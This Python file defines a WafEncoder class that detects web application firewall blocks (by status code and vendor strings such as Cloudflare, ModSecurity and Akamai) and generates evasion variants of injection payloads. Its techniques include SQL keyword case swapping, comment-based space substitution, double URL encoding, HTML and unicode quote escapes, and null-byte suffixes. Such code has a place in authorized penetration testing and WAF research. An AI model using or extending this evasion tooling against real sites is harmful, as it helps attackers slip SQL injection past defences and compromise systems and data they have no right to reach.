from urllib.parse import quote

BLOCK_CODES = {403, 406, 419, 429, 503}
BLOCK_MARKERS = [
    "access denied", "blocked", "cloudflare", "mod_security", "modsecurity",
    "incapsula", "sucuri", "akamai", "request rejected", "not acceptable",
    "forbidden", "attack detected",
]


class WafEncoder:
    """Generates payload variants for WAF evasion."""

    def __init__(self):
        self._idx = 0

    def is_blocked(self, resp: dict) -> bool:
        if not resp:
            return False
        if resp["status"] in BLOCK_CODES:
            return True
        if resp["length"] > 3000:
            return False
        low = resp["text"].lower()[:2000]
        return any(m in low for m in BLOCK_MARKERS)

    def variants(self, payload: str) -> list:
        """Return (variant, pre_encoded) tuples so callers avoid double-encoding."""
        raw = [
            (payload, False),
            (self._swap_case(payload), False),
            (payload.replace(" ", "/**/"), False),
            (payload.replace(" ", "/*!*/"), False),
            (payload.replace("'", "&#39;"), False),
            (payload.replace("'", "\\u0027"), False),
            (payload.replace("'", "%27"), True),
            (payload.replace("'", "%2527"), True),
            (quote(payload, safe=""), True),
            (payload.replace(" ", "%0A"), True),
            (payload.replace(" ", "%09"), True),
            (payload + "%00", True),
        ]
        seen, uniq = set(), []
        for val, pre_encoded in raw:
            key = (val, pre_encoded)
            if key not in seen:
                seen.add(key)
                uniq.append(key)
        return uniq

    def _swap_case(self, s: str) -> str:
        keywords = [
            "select", "union", "and", "or", "from", "where",
            "sleep", "delay", "waitfor", "cast", "convert",
        ]
        out = s
        for kw in keywords:
            i = 0
            while True:
                j = out.lower().find(kw, i)
                if j == -1:
                    break
                swapped = "".join(
                    c.upper() if k % 2 == 0 else c.lower()
                    for k, c in enumerate(out[j:j + len(kw)])
                )
                out = out[:j] + swapped + out[j + len(kw):]
                i = j + len(kw)
        return out

    def next_variant(self, payload: str):
        """Iterator for adaptive retry."""
        for v in self.variants(payload):
            yield v
